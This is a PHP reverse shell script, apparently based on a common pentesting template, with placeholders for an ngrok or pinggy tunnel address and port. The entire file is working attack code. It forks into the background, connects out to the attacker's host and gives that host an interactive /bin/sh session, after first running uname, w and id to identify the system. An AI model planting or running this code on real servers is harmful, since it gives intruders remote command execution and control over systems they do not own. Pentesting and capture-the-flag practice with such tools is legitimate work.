<?php
set_time_limit (0);
$VERSION = "1.0";
$ip = '<tunneling address>';  // Input your tunneling address here, from any source like ngrok or pinggy (e.g. 0.tcp.eu.ngrok.io)
$port = port_number; //input your tunneling port here, from any source like ngrok or pinggy (e.g. 12345)
$chunk_size = 1400;
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;

if (function_exists('pcntl_fork')) {
    $pid = pcntl_fork();
    if ($pid == -1) { exit(1); }
    if ($pid) { exit(0); }
    if (posix_setsid() == -1) { exit(1); }
    $daemon = 1;
}

chdir("/");
umask(0);

$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) { echo "$errstr ($errno)"; exit(1); }

$descriptorspec = array(
   0 => array("pipe", "r"),
   1 => array("pipe", "w"),
   2 => array("pipe", "w")
);

$process = proc_open($shell, $descriptorspec, $pipes);
if (!is_resource($process)) { exit(1); }

stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

while (1) {
    if (feof($sock)) break;
    if (feof($pipes[1])) break;

    $read_a = array($sock, $pipes[1], $pipes[2]);
    $num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

    if (in_array($sock, $read_a)) {
        $input = fread($sock, $chunk_size);
        fwrite($pipes[0], $input);
    }

    if (in_array($pipes[1], $read_a)) {
        $input = fread($pipes[1], $chunk_size);
        fwrite($sock, $input);
    }

    if (in_array($pipes[2], $read_a)) {
        $input = fread($pipes[2], $chunk_size);
        fwrite($sock, $input);
    }
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);
?>